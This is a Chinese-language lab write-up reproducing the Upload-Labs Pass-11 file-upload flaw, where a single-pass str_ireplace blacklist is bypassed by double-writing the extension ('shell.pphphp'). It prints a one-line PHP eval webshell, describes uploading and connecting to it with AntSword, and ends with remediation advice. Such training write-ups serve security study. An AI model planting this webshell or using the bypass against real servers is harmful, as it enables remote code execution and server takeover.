# Upload-Labs-11 黑名单绕过（双写绕过） 漏洞复现报告

## 1. 漏洞概述

| 项目 | 说明 |
| --- | --- |
| 漏洞类型 | 文件上传 —— 黑名单替换逻辑缺陷（双写绕过） |
| 风险等级 | 高危（可绕过黑名单，上传 PHP 文件） |
| 影响范围 | 使用 `str_ireplace` 一次性替换黑名单关键字的场景 |

## 2. 环境说明

- **靶机**：Windows 10 + phpStudy（Apache 2.4 + PHP 5.2.17）
- **攻击机**：本机（Burp Suite、蚁剑）
- **辅助工具**：Burp Suite（抓包修改文件名）

## 3. 漏洞原理分析

Pass-11 的后端使用 `str_ireplace('php', '', $file_ext)` 将文件名中的 `php` 替换为空字符串。

但该替换只执行一次，且不递归。攻击者可以将文件名构造为 `shell.pphphp`，其中 `pphphp` 中间的 `php` 被替换后，剩余部分恰好拼成 `php`，从而得到 `shell.php`。

## 4. 复现步骤

### 4.1 构建 Payload

创建一句话木马文件 `shell.pphphp`，内容为：

```php
<?php @eval($_POST['x']);?>
```

### 4.2 上传操作

在 Pass-11 页面点击“选择文件”，选中 `shell.pphphp` 并上传，页面提示“上传成功”。

### 4.3 验证 Webshell 连通性

- 访问 `http://upload-labs:83/upload/shell.php`，页面空白（说明 php 已经执行）
- 蚁剑连接 URL `http://upload-labs:83/upload/shell.php`，密码 `x`
- 连接成功，执行 `whoami` 返回 `www-data`

## 5. 风险分析

- 攻击者可利用双写技巧绕过黑名单，上传任意 PHP 文件
- 若配合其他漏洞（如文件包含），危害更大

## 6. 修复建议

- 使用递归替换或循环替换：对黑名单关键字进行多次替换直至不再变化
- 使用白名单校验：只允许业务需要的后缀，从根本上杜绝此类问题
- 对文件进行随机重命名：不依赖用户提供的文件名

## 7. 参考资料

- Upload-Labs 源码（`Pass-11/index.php`）
- PHP `str_ireplace()` 函数文档（单次替换特性）
